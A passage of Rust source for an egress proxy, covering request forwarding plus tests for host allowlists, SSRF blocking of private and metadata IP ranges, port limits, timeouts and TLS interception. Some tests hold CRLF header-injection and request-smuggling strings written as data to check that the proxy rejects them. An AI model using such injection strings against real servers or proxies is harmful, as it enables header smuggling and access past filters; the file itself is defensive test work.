            tunnel_deadline,
        )
        .await?;
        if emit_content_length && !egress_req.body.is_empty() {
            write_all_timed(
                &mut upstream,
                &egress_req.body,
                state.idle_timeout,
                tunnel_deadline,
            )
            .await?;
        }
        flush_timed(&mut upstream, state.idle_timeout, tunnel_deadline).await?;
        let remaining_max = tunnel_deadline
            .checked_duration_since(Instant::now())
            .unwrap_or(Duration::from_millis(1));
        let client = reader.into_inner();
        relay_response_only_with_timeouts(client, upstream, state.idle_timeout, remaining_max)
            .await;
        return Ok(());
    }

    let Some(mut upstream) = connect_upstream(&upstream_addrs, tunnel_deadline).await else {
        let mut s = reader.into_inner();
        return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
    };

    let incoming_framing = if meta.is_chunked {
        IncomingBodyFraming::Chunked
    } else if let Some(len) = meta.content_length {
        IncomingBodyFraming::ContentLength(len)
    } else {
        IncomingBodyFraming::None
    };
    let outbound_framing = match incoming_framing {
        IncomingBodyFraming::None => OutboundBodyFraming::None,
        IncomingBodyFraming::ContentLength(len) => OutboundBodyFraming::ContentLength(len),
        IncomingBodyFraming::Chunked => OutboundBodyFraming::Chunked,
    };
    let wire_version = if matches!(outbound_framing, OutboundBodyFraming::Chunked) {
        "HTTP/1.1"
    } else {
        version
    };
    let canonical_host = format_host_header(&host, port, false);
    let mut outbound = format!(
        "{method} {path} {wire_version}\r\nHost: {canonical_host}\r\nConnection: close\r\n"
    );
    for (name, val) in &meta.headers {
        let lname = name.to_ascii_lowercase();
        if lname == "host"
            || lname == "content-length"
            || lname == "transfer-encoding"
            || (lname == "expect" && is_expect_100_continue(val))
            || is_standard_hop_by_hop_header(&lname)
            || meta.hop_by_hop.iter().any(|h| h == &lname)
        {
            continue;
        }
        outbound.push_str(name);
        outbound.push_str(": ");
        outbound.push_str(val);
        outbound.push_str("\r\n");
    }
    match outbound_framing {
        OutboundBodyFraming::None => {}
        OutboundBodyFraming::ContentLength(len) => {
            outbound.push_str(&format!("Content-Length: {len}\r\n"));
        }
        OutboundBodyFraming::Chunked => {
            outbound.push_str("Transfer-Encoding: chunked\r\n");
        }
    }
    outbound.push_str("\r\n");

    if write_all_timed(
        &mut upstream,
        outbound.as_bytes(),
        state.idle_timeout,
        tunnel_deadline,
    )
    .await
    .is_err()
    {
        let mut s = reader.into_inner();
        return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
    }
    let has_nonempty_body = matches!(
        incoming_framing,
        IncomingBodyFraming::Chunked | IncomingBodyFraming::ContentLength(1..)
    );
    if client_expects_100
        && version == "HTTP/1.1"
        && has_nonempty_body
        && reader.buffer().is_empty()
        && (write_all_timed(
            reader.get_mut(),
            b"HTTP/1.1 100 Continue\r\n\r\n",
            state.idle_timeout,
            tunnel_deadline,
        )
        .await
        .is_err()
            || flush_timed(reader.get_mut(), state.idle_timeout, tunnel_deadline)
                .await
                .is_err())
    {
        drop(upstream);
        return Ok(());
    }

    // Strictly frame request #1's body (Content-Length / chunked) and drop any trailing or
    // pipelined bytes so a second HTTP request with a disallowed `Host:` can NEVER sneak through
    // to a shared CDN/ALB upstream IP.
    match stream_framed_request_body(
        &mut reader,
        &mut upstream,
        incoming_framing,
        outbound_framing,
        BodyInspectionMode::StreamPassthrough,
        &host,
        state.idle_timeout,
        tunnel_deadline,
    )
    .await
    {
        Ok(_) => {}
        Err(StreamBodyError::ClientMalformed) => {
            drop(upstream);
            let mut s = reader.into_inner();
            return send_bad_request(&mut s).await;
        }
        Err(StreamBodyError::UpstreamIo) => {
            drop(upstream);
            let mut s = reader.into_inner();
            return send_bad_gateway(&mut s).await;
        }
        Err(StreamBodyError::Timeout) | Err(StreamBodyError::Aborted { .. }) => {
            drop(upstream);
            return Ok(());
        }
    }

    let remaining_max = tunnel_deadline
        .checked_duration_since(Instant::now())
        .unwrap_or(Duration::from_millis(1));
    let client = reader.into_inner();
    // ALWAYS use response-only relay so pipelined request #2 is NEVER forwarded upstream.
    relay_response_only_with_timeouts(client, upstream, state.idle_timeout, remaining_max).await;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::AsyncReadExt;
    use tokio::sync::mpsc;

    #[test]
    fn allowlist_expands_presets_and_matches_wildcards_and_ipv6() {
        let expanded = expand_allowlist(&[
            "pypi".into(),
            "*.example.com".into(),
            "https://api.foo.test:8443/v1".into(),
            "[2001:db8::1]:443".into(),
            "2001:db8::2".into(),
        ]);
        assert!(is_host_allowed("pypi.org", &expanded));
        assert!(is_host_allowed("files.pythonhosted.org", &expanded));
        assert!(is_host_allowed("api.example.com", &expanded));
        assert!(is_host_allowed("api.foo.test", &expanded));
        assert!(is_host_allowed("2001:db8::1", &expanded));
        assert!(is_host_allowed("2001:db8::2", &expanded));
        assert!(!is_host_allowed("example.com", &expanded));
        assert!(!is_host_allowed("evil.org", &expanded));
    }

    #[test]
    fn ssrf_blocks_extended_ipv4_and_ipv6_ranges() {
        for ip in [
            "0.1.2.3",
            "127.0.0.1",
            "10.0.0.5",
            "100.64.0.1",
            "172.16.1.1",
            "192.168.1.1",
            "169.254.169.254",
            "198.18.0.1",
            "198.19.255.254",
            "240.0.0.1",
            "::1",
            "fe80::1",
            "fec0::1",
            "fc00::1",
            "64:ff9b::127.0.0.1",
            "64:ff9b:1::1",
            "::127.0.0.1",
            "::ffff:0:127.0.0.1",
            "::ffff:127.0.0.1",
            "2002:7f00:1::",
            "2001::1",
        ] {
            assert!(is_blocked_ip(ip.parse().unwrap()), "expected {ip} blocked");
        }
        assert!(!is_blocked_ip("93.184.216.34".parse().unwrap()));
        assert!(!is_blocked_ip(
            "2606:2800:220:1:248:1893:25c8:1946".parse().unwrap()
        ));
    }

    #[tokio::test]
    async fn proxy_rejects_disallowed_loopback_ports_and_missing_auth() {
        let proxy = EgressProxy::start(
            "127.0.0.1:0".parse().unwrap(),
            vec!["127.0.0.1".into(), "example.com".into()],
        )
        .await
        .unwrap();

        // Disallowed host -> 403
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(b"CONNECT evil.invalid:443 HTTP/1.1\r\nHost: evil.invalid:443\r\n\r\n")
            .await
            .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 403"), "got: {resp}");

        // Disallowed CONNECT port -> 403
        let mut s_port = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_port
            .write_all(b"CONNECT example.com:22 HTTP/1.1\r\nHost: example.com:22\r\n\r\n")
            .await
            .unwrap();
        let mut resp_port = String::new();
        s_port.read_to_string(&mut resp_port).await.unwrap();
        assert!(resp_port.starts_with("HTTP/1.1 403"), "got: {resp_port}");

        // Disallowed plain HTTP port -> 403 (matches CONNECT port allowlist)
        let mut s_http_port = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_http_port
            .write_all(
                b"GET http://example.com:8080/secret HTTP/1.1\r\nHost: example.com:8080\r\n\r\n",
            )
            .await
            .unwrap();
        let mut resp_http_port = String::new();
        s_http_port
            .read_to_string(&mut resp_http_port)
            .await
            .unwrap();
        assert!(
            resp_http_port.starts_with("HTTP/1.1 403"),
            "expected 403 for plain HTTP port 8080, got: {resp_http_port}"
        );

        // Explicitly listed loopback IP -> STILL blocked by SSRF guard (403)
        let mut s2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s2.write_all(b"CONNECT 127.0.0.1:443 HTTP/1.1\r\nHost: 127.0.0.1:443\r\n\r\n")
            .await
            .unwrap();
        let mut resp2 = String::new();
        s2.read_to_string(&mut resp2).await.unwrap();
        assert!(resp2.starts_with("HTTP/1.1 403"), "got: {resp2}");

        // HTTP request to disallowed host -> 403
        let mut s3 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s3.write_all(b"GET http://blocked.invalid/test HTTP/1.1\r\nHost: blocked.invalid\r\n\r\n")
            .await
            .unwrap();
        let mut resp3 = String::new();
        s3.read_to_string(&mut resp3).await.unwrap();
        assert!(resp3.starts_with("HTTP/1.1 403"), "got: {resp3}");

        // Auth-protected proxy rejects unauthenticated / wrong-token requests with 407.
        let auth_proxy = EgressProxy::start_with_auth(
            "127.0.0.1:0".parse().unwrap(),
            vec!["example.com".into()],
            Some("a2Vsc29uOnNlY3JldA==".into()),
        )
        .await
        .unwrap();
        let mut sa = TcpStream::connect(auth_proxy.local_addr()).await.unwrap();
        sa.write_all(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n")
            .await
            .unwrap();
        let mut ra = String::new();
        sa.read_to_string(&mut ra).await.unwrap();
        assert!(ra.starts_with("HTTP/1.1 407"), "got: {ra}");

        let mut sb = TcpStream::connect(auth_proxy.local_addr()).await.unwrap();
        sb.write_all(
            b"CONNECT evil.invalid:443 HTTP/1.1\r\nHost: evil.invalid:443\r\nProxy-Authorization: Basic a2Vsc29uOnNlY3JldA==\r\n\r\n",
        )
        .await
        .unwrap();
        let mut rb = String::new();
        sb.read_to_string(&mut rb).await.unwrap();
        assert!(rb.starts_with("HTTP/1.1 403"), "got: {rb}");
    }

    async fn spawn_echo_upstream() -> (SocketAddr, mpsc::UnboundedReceiver<String>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let (tx, rx) = mpsc::unbounded_channel();
        tokio::spawn(async move {
            while let Ok((stream, _)) = listener.accept().await {
                let tx = tx.clone();
                tokio::spawn(async move {
                    let mut reader = BufReader::new(stream);
                    let mut raw = Vec::new();
                    let mut content_len = 0usize;
                    loop {
                        let mut line = String::new();
                        let n = reader.read_line(&mut line).await.unwrap_or(0);
                        if n == 0 {
                            break;
                        }
                        if let Some((k, v)) = line.split_once(':')
                            && k.trim().eq_ignore_ascii_case("content-length")
                        {
                            content_len = v.trim().parse().unwrap_or(0);
                        }
                        raw.extend_from_slice(line.as_bytes());
                        if line == "\r\n" || line == "\n" {
                            break;
                        }
                    }
                    if content_len > 0 {
                        let mut body = vec![0u8; content_len];
                        let _ = reader.read_exact(&mut body).await;
                        raw.extend_from_slice(&body);
                    }
                    let text = String::from_utf8_lossy(&raw).into_owned();
                    let _ = tx.send(text);
                    let mut stream = reader.into_inner();
                    let resp =
                        "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK";
                    let _ = stream.write_all(resp.as_bytes()).await;
                    let _ = stream.shutdown().await;
                });
            }
        });
        (addr, rx)
    }

    struct TaggingMockHook;

    impl EgressRequestHook for TaggingMockHook {
        fn on_http_request(
            &self,
            context: Option<&str>,
            req: &mut EgressHttpRequest,
        ) -> kelson_core::Result<()> {
            if req.request_target.contains("/deny") {
                return Err(KelsonError::InvalidArgument(
                    "blocked by test hook".to_string(),
                ));
            }
            req.headers.push((
                "X-Hook-Context".to_string(),
                context.unwrap_or("none").to_string(),
            ));
            req.headers.push((
                "X-Hook-Target".to_string(),
                format!("{}:{}", req.target_host, req.target_port),
            ));
            // Deliberately attempt CRLF header injection to verify proxy strips unsafe values.
            req.headers
                .push(("X-Unsafe".to_string(), "ok\r\nX-Injected: bad".to_string()));
            if !req.body.is_empty() {
                req.body.extend_from_slice(b"+tagged");
            }
            Ok(())
        }
    }

    #[tokio::test]
    async fn request_hook_tags_requests_updates_content_length_and_sanitizes_crlf() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.hook.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(TaggingMockHook)),
            Some("ws_ctx_42".to_string()),
        )
        .await
        .unwrap();

        // 1. POST with Content-Length: hook appends body suffix, proxy updates Content-Length
        //    and strips CRLF-tainted headers.
        let body = "hello";
        let req = format!(
            "POST http://api.hook.test/v1/items HTTP/1.1\r\n\
             Host: api.hook.test\r\n\
             Content-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(req.as_bytes()).await.unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp}");

        let got = captured_rx.recv().await.unwrap();
        assert!(got.contains("X-Hook-Context: ws_ctx_42\r\n"), "got: {got}");
        assert!(
            got.contains("X-Hook-Target: api.hook.test:80\r\n"),
            "got: {got}"
        );
        assert!(!got.contains("X-Injected"), "CRLF header leaked: {got}");
        assert!(
            !got.contains("X-Unsafe"),
            "unsafe header not dropped: {got}"
        );
        let expected_body = "hello+tagged";
        assert!(
            got.contains(&format!("Content-Length: {}\r\n", expected_body.len())),
            "Content-Length not recalculated: {got}"
        );
        assert!(got.ends_with(expected_body), "unexpected body: {got}");

        // 2. Chunked request body is decoded, mutated by hook, and emitted with Content-Length.
        let chunk_payload = "chunk";
        let chunked_req = format!(
            "POST http://api.hook.test/chunked HTTP/1.1\r\n\
             Host: api.hook.test\r\n\
             Transfer-Encoding: chunked\r\n\r\n\
             {:x}\r\n{chunk_payload}\r\n0\r\n\r\n",
            chunk_payload.len()
        );
        let mut s_chunk = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_chunk.write_all(chunked_req.as_bytes()).await.unwrap();
        let mut resp_chunk = String::new();
        s_chunk.read_to_string(&mut resp_chunk).await.unwrap();
        assert!(resp_chunk.starts_with("HTTP/1.1 200"), "got: {resp_chunk}");
        let got_chunk = captured_rx.recv().await.unwrap();
        assert!(
            got_chunk.contains("Content-Length: 12\r\n") && got_chunk.ends_with("chunk+tagged"),
            "unexpected chunked result: {got_chunk}"
        );

        // 3. Hook rejection returns 403 Forbidden and never contacts upstream.
        let mut s_deny = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_deny
            .write_all(b"GET http://api.hook.test/deny HTTP/1.1\r\nHost: api.hook.test\r\n\r\n")
            .await
            .unwrap();
        let mut resp_deny = String::new();
        s_deny.read_to_string(&mut resp_deny).await.unwrap();
        assert!(resp_deny.starts_with("HTTP/1.1 403"), "got: {resp_deny}");
        assert!(captured_rx.try_recv().is_err());
    }

    #[tokio::test]
    async fn live_request_hook_update_takes_effect_immediately() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["api.dynamic.test".into()],
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();

        proxy.set_hook_context(Some("dyn_ctx".to_string()));
        proxy.set_request_hook(Some(Arc::new(TaggingMockHook)));

        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(b"GET http://api.dynamic.test/ping HTTP/1.1\r\nHost: api.dynamic.test\r\n\r\n")
            .await
            .unwrap();
        let _ = s.shutdown().await;
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp}");
        let got = captured_rx.recv().await.unwrap();
        assert!(
            got.contains("X-Hook-Context: dyn_ctx\r\n"),
            "expected dynamic hook header: {got}"
        );

        // Clearing hook restores pass-through behavior immediately.
        proxy.set_request_hook(None);
        let mut s2 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s2.write_all(
            b"GET http://api.dynamic.test/ping HTTP/1.1\r\nHost: api.dynamic.test\r\n\r\n",
        )
        .await
        .unwrap();
        let _ = s2.shutdown().await;
        let mut resp2 = String::new();
        s2.read_to_string(&mut resp2).await.unwrap();
        assert!(resp2.starts_with("HTTP/1.1 200"), "got: {resp2}");
        let got2 = captured_rx.recv().await.unwrap();
        assert!(
            !got2.contains("X-Hook-Context"),
            "cleared hook should no longer tag requests: {got2}"
        );
    }

    #[tokio::test]
    async fn idle_and_max_duration_timeouts_close_stalled_connect_tunnels() {
        // Upstream accepts CONNECT tunnel and stays completely silent forever.
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream_addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            let mut held = Vec::new();
            while let Ok((stream, _)) = listener.accept().await {
                held.push(stream);
            }
        });

        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["tunnel.test".into()],
                idle_timeout: Duration::from_millis(120),
                max_tunnel_duration: Duration::from_secs(5),
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();

        let mut client = TcpStream::connect(proxy.local_addr()).await.unwrap();
        client
            .write_all(b"CONNECT tunnel.test:443 HTTP/1.1\r\nHost: tunnel.test:443\r\n\r\n")
            .await
            .unwrap();
        let mut buf = [0u8; 64];
        let n = client.read(&mut buf).await.unwrap();
        assert!(
            String::from_utf8_lossy(&buf[..n]).starts_with("HTTP/1.1 200"),
            "expected 200 Connection Established"
        );

        // Stay completely idle; proxy must close the tunnel around idle_timeout (120ms), well under 1s.
        let t0 = Instant::now();
        let eof_n = tokio::time::timeout(Duration::from_secs(2), client.read(&mut buf))
            .await
            .expect("idle tunnel was not closed before timeout")
            .unwrap();
        assert_eq!(eof_n, 0, "expected EOF when idle tunnel closes");
        assert!(
            t0.elapsed() >= Duration::from_millis(80) && t0.elapsed() < Duration::from_secs(1),
            "unexpected idle close duration: {:?}",
            t0.elapsed()
        );

        // Now verify max_tunnel_duration caps even an active trickle tunnel.
        let chatty_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let chatty_addr = chatty_listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((mut stream, _)) = chatty_listener.accept().await {
                tokio::spawn(async move {
                    loop {
                        if stream.write_all(b"x").await.is_err() {
                            break;
                        }
                        tokio::time::sleep(Duration::from_millis(40)).await;
                    }
                });
            }
        });
        let max_proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["chatty.test".into()],
                idle_timeout: Duration::from_secs(5),
                max_tunnel_duration: Duration::from_millis(200),
                test_upstream_override: Some(chatty_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();
        let mut c2 = TcpStream::connect(max_proxy.local_addr()).await.unwrap();
        c2.write_all(b"CONNECT chatty.test:443 HTTP/1.1\r\nHost: chatty.test:443\r\n\r\n")
            .await
            .unwrap();
        let n2 = c2.read(&mut buf).await.unwrap();
        assert!(String::from_utf8_lossy(&buf[..n2]).starts_with("HTTP/1.1 200"));
        let hello = build_test_client_hello(Some("chatty.test"));
        c2.write_all(&hello).await.unwrap();
        c2.flush().await.unwrap();
        let t1 = Instant::now();
        let mut drained = Vec::new();
        tokio::time::timeout(Duration::from_secs(2), c2.read_to_end(&mut drained))
            .await
            .expect("active tunnel was not closed at max_tunnel_duration")
            .unwrap();
        assert!(
            !drained.is_empty(),
            "expected active trickle bytes before max_tunnel_duration"
        );
        assert!(
            t1.elapsed() >= Duration::from_millis(140) && t1.elapsed() < Duration::from_secs(1),
            "unexpected max duration close time: {:?}",
            t1.elapsed()
        );
    }

    #[test]
    fn host_header_wraps_bare_ipv6_literals_and_omits_default_ports() {
        assert_eq!(format_host_header("example.com", 80, false), "example.com");
        assert_eq!(
            format_host_header("example.com", 8080, false),
            "example.com:8080"
        );
        assert_eq!(format_host_header("example.com", 443, true), "example.com");
        assert_eq!(
            format_host_header("example.com", 8443, true),
            "example.com:8443"
        );
        assert_eq!(
            format_host_header("2001:db8::1", 80, false),
            "[2001:db8::1]"
        );
        assert_eq!(
            format_host_header("2001:db8::1", 8080, false),
            "[2001:db8::1]:8080"
        );
        assert_eq!(
            format_host_header("2001:db8::1", 443, true),
            "[2001:db8::1]"
        );
        assert_eq!(
            format_host_header("2001:db8::1", 8443, true),
            "[2001:db8::1]:8443"
        );
    }

    #[tokio::test]
    async fn non_hook_passthrough_rejects_embedded_cr_headers_and_brackets_ipv6_host() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["api.plain.test".into(), "2001:db8::1".into()],
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();

        // Embedded bare `\r` inside a header value in non-hook plain-HTTP pass-through -> 400 Bad Request, never forwarded.
        let mut s_bad = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_bad
            .write_all(
                b"GET http://api.plain.test/ok HTTP/1.1\r\nHost: api.plain.test\r\nX-Test: benign\rX-Smuggled: evil\r\n\r\n",
            )
            .await
            .unwrap();
        let mut resp_bad = String::new();
        s_bad.read_to_string(&mut resp_bad).await.unwrap();
        assert!(
            resp_bad.starts_with("HTTP/1.1 400"),
            "expected 400 Bad Request for embedded CR header, got: {resp_bad}"
        );
        assert!(
            captured_rx.try_recv().is_err(),
            "embedded CR request must never reach upstream"
        );

        // Bare IPv6 URL target gets canonical bracketed `Host: [2001:db8::1]` in pass-through.
        let mut s_v6 = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_v6.write_all(b"GET http://[2001:db8::1]/v6 HTTP/1.1\r\nHost: [2001:db8::1]\r\n\r\n")
            .await
            .unwrap();
        let _ = s_v6.shutdown().await;
        let mut resp_v6 = String::new();
        s_v6.read_to_string(&mut resp_v6).await.unwrap();
        assert!(resp_v6.starts_with("HTTP/1.1 200"), "got: {resp_v6}");
        let got_v6 = captured_rx.recv().await.unwrap();
        assert!(
            got_v6.contains("Host: [2001:db8::1]\r\n"),
            "expected bracketed IPv6 Host header, got: {got_v6}"
        );
    }

    #[tokio::test]
    async fn upgrade_tls_forwards_rewritten_request_over_verified_tls_and_never_plaintext() {
        let up_pki = test_tls::generate_test_pki(&["api.tls.test"]);
        let (tls_upstream_addr, mut captured_rx) =
            test_tls::spawn_tls_echo_upstream(up_pki.server_config.clone()).await;

        struct UpgradeTlsHook;
        impl EgressRequestHook for UpgradeTlsHook {
            fn on_http_request(
                &self,
                context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                if req.request_target.contains("/block") {
                    return Err(KelsonError::InvalidArgument(
                        "blocked before TLS upgrade".to_string(),
                    ));
                }
                req.headers.push((
                    "Authorization".to_string(),
                    format!("Bearer token-for-{}", context.unwrap_or("none")),
                ));
                req.upgrade_tls = true;
                Ok(())
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.tls.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![up_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(UpgradeTlsHook)),
            Some("ws_tls_99".to_string()),
        )
        .await
        .unwrap();

        // 1. Plain HTTP client request -> hook sets `upgrade_tls = true` -> upstream receives it ONLY over verified TLS.
        let body = r#"{"msg":"hi"}"#;
        let req = format!(
            "POST http://api.tls.test/v1/chat HTTP/1.1\r\nHost: api.tls.test\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(req.as_bytes()).await.unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp}");
        assert!(resp.ends_with("TLS-OK"), "got: {resp}");

        let got = captured_rx.recv().await.unwrap();
        assert!(
            got.starts_with("POST /v1/chat HTTP/1.1\r\n"),
            "unexpected upstream request line: {got}"
        );
        assert!(
            got.contains("Host: api.tls.test\r\n"),
            "expected TLS default-port Host header without :443, got: {got}"
        );
        assert!(
            got.contains("Authorization: Bearer token-for-ws_tls_99\r\n"),
            "injected credential missing from encrypted upstream request: {got}"
        );
        assert!(got.ends_with(body), "body mismatch: {got}");

        // 2. Hook rejection returns 403 and NEVER contacts upstream.
        let mut s_block = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_block
            .write_all(b"GET http://api.tls.test/block HTTP/1.1\r\nHost: api.tls.test\r\n\r\n")
            .await
            .unwrap();
        let mut resp_block = String::new();
        s_block.read_to_string(&mut resp_block).await.unwrap();
        assert!(resp_block.starts_with("HTTP/1.1 403"), "got: {resp_block}");
        assert!(captured_rx.try_recv().is_err());

        // 3. Plaintext upstream server MUST fail TLS handshake (502) and NEVER receive credentials in plaintext!
        let (plain_upstream_addr, mut plain_rx) = spawn_echo_upstream().await;
        let proxy_vs_plain = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.tls.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(plain_upstream_addr),
                test_upstream_root_certs: vec![up_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(UpgradeTlsHook)),
            Some("ws_no_leak".to_string()),
        )
        .await
        .unwrap();
        let mut s_plain = TcpStream::connect(proxy_vs_plain.local_addr())
            .await
            .unwrap();
        s_plain
            .write_all(b"GET http://api.tls.test/v1/secret HTTP/1.1\r\nHost: api.tls.test\r\n\r\n")
            .await
            .unwrap();
        let mut resp_plain = String::new();
        s_plain.read_to_string(&mut resp_plain).await.unwrap();
        assert!(
            resp_plain.starts_with("HTTP/1.1 502"),
            "expected 502 Bad Gateway when upstream is not TLS, got: {resp_plain}"
        );
        // Any bytes seen by the plaintext server must ONLY be TLS ClientHello, NEVER the injected Bearer token!
        if let Ok(seen) = plain_rx.try_recv() {
            assert!(
                !seen.contains("token-for-ws_no_leak") && !seen.contains("Authorization"),
                "plaintext upstream MUST never receive injected credentials: {seen:?}"
            );
        }
    }

    #[tokio::test]
    async fn connect_tls_interception_invokes_hook_enforces_403_and_forwards_over_upstream_tls() {
        // Distinct CA + server cert for proxy MITM side vs real upstream TLS server.
        let mitm_pki = test_tls::generate_test_pki(&["api.connect.test"]);
        let upstream_pki = test_tls::generate_test_pki(&["api.connect.test"]);

        let (tls_upstream_addr, mut captured_rx) =
            test_tls::spawn_tls_echo_upstream(upstream_pki.server_config.clone()).await;

        struct MitmConnectHook {
            server_config: Arc<rustls::ServerConfig>,
        }

        impl EgressRequestHook for MitmConnectHook {
            fn on_http_request(
                &self,
                context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                if req.request_target.contains("/forbidden") {
                    return Err(KelsonError::InvalidArgument(
                        "dlp rejected inside CONNECT".to_string(),
                    ));
                }
                req.headers.push((
                    "X-Vault-Token".to_string(),
                    format!("real-tok-{}", context.unwrap_or("none")),
                ));
                Ok(())
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                host: &str,
                port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                if host == "api.connect.test" && port == 443 {
                    Ok(Some(Arc::clone(&self.server_config)))
                } else {
                    Ok(None)
                }
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.connect.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![upstream_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(MitmConnectHook {
                server_config: mitm_pki.server_config.clone(),
            })),
            Some("ws_mitm_7".to_string()),
        )
        .await
        .unwrap();

        let client_tls =
            test_tls::build_test_tls_connector(std::slice::from_ref(&mitm_pki.ca_cert));

        // 1. Allowed HTTPS requests over CONNECT (testing 2 sequential requests on one keep-alive TLS tunnel!).
        let mut raw = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw.write_all(
            b"CONNECT api.connect.test:443 HTTP/1.1\r\nHost: api.connect.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut conn_buf = [0u8; 64];
        let n = raw.read(&mut conn_buf).await.unwrap();
        let conn_resp = String::from_utf8_lossy(&conn_buf[..n]);
        assert!(
            conn_resp.starts_with("HTTP/1.1 200"),
            "expected 200 Connection Established, got: {conn_resp}"
        );

        let mut tls_stream = client_tls
            .connect(
                ServerName::try_from("api.connect.test".to_string()).unwrap(),
                raw,
            )
            .await
            .expect("client TLS handshake with proxy MITM ServerConfig failed");

        // Request 1 (keep-alive)
        let req1 =
            "POST /v1/first HTTP/1.1\r\nHost: api.connect.test\r\nContent-Length: 4\r\n\r\nping";
        tls_stream.write_all(req1.as_bytes()).await.unwrap();
        tls_stream.flush().await.unwrap();

        let mut tls_reader = BufReader::new(tls_stream);
        let r1_hdrs = read_header_lines(&mut tls_reader).await.unwrap().unwrap();
        assert!(
            r1_hdrs[0].starts_with("HTTP/1.1 200"),
            "unexpected r1 status: {:?}",
            r1_hdrs
        );
        let mut r1_body = [0u8; 6];
        tls_reader.read_exact(&mut r1_body).await.unwrap();
        assert_eq!(&r1_body, b"TLS-OK");

        let got1 = captured_rx.recv().await.unwrap();
        assert!(
            got1.starts_with("POST /v1/first HTTP/1.1\r\n"),
            "got1: {got1}"
        );
        assert!(
            got1.contains("X-Vault-Token: real-tok-ws_mitm_7\r\n"),
            "hook header missing on CONNECT request 1: {got1}"
        );
        assert!(got1.ends_with("ping"), "got1 body: {got1}");

        // Request 2 on the SAME decrypted TLS tunnel (Connection: close)
        let req2 = "GET /v1/second HTTP/1.1\r\nHost: api.connect.test\r\nConnection: close\r\n\r\n";
        tls_reader
            .get_mut()
            .write_all(req2.as_bytes())
            .await
            .unwrap();
        tls_reader.get_mut().flush().await.unwrap();
        let mut r2_all = String::new();
        tls_reader.read_to_string(&mut r2_all).await.unwrap();
        assert!(r2_all.starts_with("HTTP/1.1 200"), "got r2: {r2_all}");
        assert!(r2_all.ends_with("TLS-OK"), "got r2: {r2_all}");

        let got2 = captured_rx.recv().await.unwrap();
        assert!(
